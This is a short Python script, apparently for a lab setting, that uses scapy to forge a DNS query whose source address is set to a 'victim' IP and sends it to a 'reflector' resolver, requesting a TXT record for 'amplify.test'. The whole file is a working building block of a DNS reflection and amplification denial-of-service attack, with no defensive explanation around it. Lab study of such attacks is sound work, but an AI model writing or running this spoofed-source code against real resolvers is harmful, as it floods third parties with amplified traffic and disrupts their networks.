from scapy.all import IP, UDP, DNS, DNSQR, send

REFLECTOR_IP = "10.0.1.1"
VICTIM_IP = "10.0.2.2"

query = (
    IP(src=VICTIM_IP, dst=REFLECTOR_IP) /
    UDP(sport=40000, dport=53) /
    DNS(
        rd=1,
        qd=DNSQR(
            qname="amplify.test",
            qtype="TXT"
        )
    )
)

print("Sending controlled spoofed-source DNS query...")
send(query, verbose=False)

print("Query sent.")
